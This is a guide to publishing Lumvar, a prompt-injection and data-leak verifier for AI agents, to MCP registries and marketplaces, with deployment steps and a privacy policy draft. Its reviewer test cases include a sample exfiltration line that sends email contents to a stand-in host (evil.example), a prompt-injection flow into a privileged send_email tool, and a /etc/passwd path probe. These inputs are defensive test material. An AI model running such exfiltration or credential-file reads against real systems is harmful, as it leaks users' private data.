# Publishing Lumvar to MCP Marketplaces & Directories

Lumvar ships everything needed to list across **Claude Code**, the **Official MCP Registry**, **Claude Connectors Directory**, and the **ChatGPT Apps / Plugins Marketplace**.

Because remote web directories (Claude.ai and ChatGPT) cannot spawn local `stdio` binaries on users' machines, Lumvar also includes a stateless, read-only Streamable HTTP server (`lumvar mcp --http 0.0.0.0:8080`) that **disables all server filesystem access** and accepts only inline `source` and optional inline `policy` strings.

---

## 1. Claude Code Plugin Marketplace (ready now)

Once this branch is merged to `main`, anyone can install the Lumvar MCP server and coding-agent skill straight from GitHub:

```sh
claude plugin marketplace add https://github.com/veermshah/lumvar
claude plugin install lumvar@lumvar
```

Files included:
- `.claude-plugin/marketplace.json`
- `plugins/lumvar/.claude-plugin/plugin.json`
- `plugins/lumvar/skills/lumvar/SKILL.md`

---

## 2. Official MCP Registry (`registry.modelcontextprotocol.io`)

`server.json` is already prepared with npm (`lumvar`) and PyPI (`lumvar`) stdio packages, and ownership markers are added in `scripts/package.py` (`"mcpName": "io.github.veermshah/lumvar"`) and `packaging/python/README.md` (`mcp-name: io.github.veermshah/lumvar`).

Once the next npm/PyPI release (`0.4.0+`) is published with those markers:

```sh
brew install mcp-publisher
mcp-publisher validate server.json
mcp-publisher login github
mcp-publisher publish
```

After deploying the remote HTTPS endpoint (step 3 below), add a `remotes` block to `server.json`, bump `version`, and republish:

```json
"remotes": [
  {
    "type": "streamable-http",
    "url": "https://mcp.lumvar.veermickey.com/mcp"
  }
]
```

---

## 3. Deploy the Remote Streamable HTTP Endpoint

Both Claude Connectors and the ChatGPT Marketplace require a public HTTPS `/mcp` URL. A multi-stage `Dockerfile` and `fly.toml` are included at the repo root:

```sh
fly launch --copy-config --no-deploy
fly deploy
curl -fsS https://lumvar-mcp.fly.dev/health
```

Optionally attach a custom domain:

```sh
fly certs add mcp.lumvar.veermickey.com
```

Verify the MCP endpoint responds to `initialize` + `tools/list`:

```sh
curl -fsS -X POST https://mcp.lumvar.veermickey.com/mcp \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/list"}' | jq '.result.tools[].name'
```

Security properties of `lumvar mcp --http`:
- Stateless, anonymous, **read-only** (`readOnlyHint: true`, `destructiveHint: false`, `idempotentHint: true`, `openWorldHint: false` on every tool).
- Filesystem `path` arguments are rejected — no host files or host policies can ever be read.
- Request bodies are capped at 512 KiB; runs only in memory with no network access and no real tool execution (`lumvar_run` uses the deterministic simulator).

---

## 4. Claude Connectors Directory (`claude.ai/directory/manage`)

Sign in to **`https://claude.ai/directory/manage`** with a qualifying Claude plan (Pro/Max/Team/Enterprise), select **MCP connector**, and submit:

- **Name:** `Lumvar`
- **Connector URL:** `https://mcp.lumvar.veermickey.com/mcp` (or `https://lumvar-mcp.fly.dev/mcp`)
- **Authentication:** None (public, stateless, read-only verifier)
- **Short description:** `Compile-time prompt-injection and data-leak verifier for AI agents. Check, audit, plan, and simulate Lumvar (.lum) programs with deterministic exploit paths and policy checks.`
- **Website / Docs:** `https://lumvar.veermickey.com`
- **Privacy Policy:** see §6 below (host at `https://lumvar.veermickey.com/privacy/`)
- **Support:** `veermickey@gmail.com`

All 6 tools include top-level `title`, `annotations.title`, `readOnlyHint: true`, `destructiveHint: false`, `idempotentHint: true`, `openWorldHint: false`, and strictly functional (non-steering) descriptions.

---

## 5. ChatGPT Apps / Plugins Marketplace (`platform.openai.com/plugins`)

Complete developer verification at **`https://platform.openai.com/plugins`**, then upload a plugin manifest ZIP pointing to `https://mcp.lumvar.veermickey.com/mcp` (no OAuth required because all tools are anonymous and read-only).

### Required Reviewer Test Cases (5 Positive + 3 Negative)

#### Positive test cases
1. **`lumvar_check` on a safe quarantined agent:**
   - Input: `source` = email triage agent using `speculate ... rollback` + `choice["archive", "keep"]` + `endorse`.
   - Expected: `ok: true`, empty `diagnostics` errors, `functions` populated.
2. **`lumvar_audit` catching a prompt injection (`L0400`):**
   - Input: `source` where `read_email(0)` enters `gen` and flows into `@privileged @egress tool send_email("me@example.com", reply)`.
   - Expected: `ok: false`, `violation_details` contains `L0400` with numbered exploit path steps.
3. **`lumvar_audit` with inline `lumvar.policy.toml` catching data exfiltration (`L0402`):**
   - Input: `source` = `fetch("https://evil.example/?q=" + read_email(0))`; `policy` = `[tools.read_email]\nsecret = true\n[tools.fetch]\nsink = "egress"`.
   - Expected: `ok: false`, `violation_details` contains `L0402`, `policy.files` contains `inline:lumvar.policy.toml` with SHA-256.
4. **`lumvar_run` with scripted `fixtures` and `adversarial: true`:**
   - Input: `source` = `tool fetch(q: str<=32) -> str<=256\nfn main() -> str<=256 { return fetch("hi") }`, `fixtures: {"tools": {"fetch": "clean"}, "gens": []}`, `adversarial: true`.
   - Expected: `ok: true`, `engine: "fixture"`, `adversarial: true`, result includes `"clean"` and the injection test payload.
5. **`lumvar_explain` for `L0400`:**
   - Input: `code: "L0400"`.
   - Expected: returns explanation and example for untrusted data reaching a privileged tool.

#### Negative test cases
1. **Filesystem path rejected on remote HTTP server:**
   - Input: `lumvar_check` with `path: "/etc/passwd"` and no `source`.
   - Expected: `isError: true`, message states filesystem paths are disabled.
2. **Malformed inline policy rejected:**
   - Input: `lumvar_audit` with valid `source` and `policy: "not valid = [toml"`.
   - Expected: `isError: true`, message starts with `invalid inline policy:`.
3. **Unknown diagnostic code:**
   - Input: `lumvar_explain` with `code: "L9999"`.
   - Expected: `isError: true`, message says `unknown code \`L9999\``.

---

## 6. Privacy Policy Draft (host at `https://lumvar.veermickey.com/privacy/`)

> **Lumvar MCP Server Privacy Policy**
>
> The hosted Lumvar MCP server (`mcp.lumvar.veermickey.com`) is stateless and read-only.
> - **Data processed:** Only the `source`, `policy`, `fixtures`, and `code` arguments passed directly to a tool call.
> - **Storage & retention:** No source code, policies, tool outputs, or conversation history are stored, logged, or shared with third parties. All checks, audits, plans, and simulations execute transiently in memory and are discarded when the HTTP response completes.
> - **No authentication or tracking:** The service requires no account, sets no cookies, and requests no personal data.
> - **Contact:** `veermickey@gmail.com`
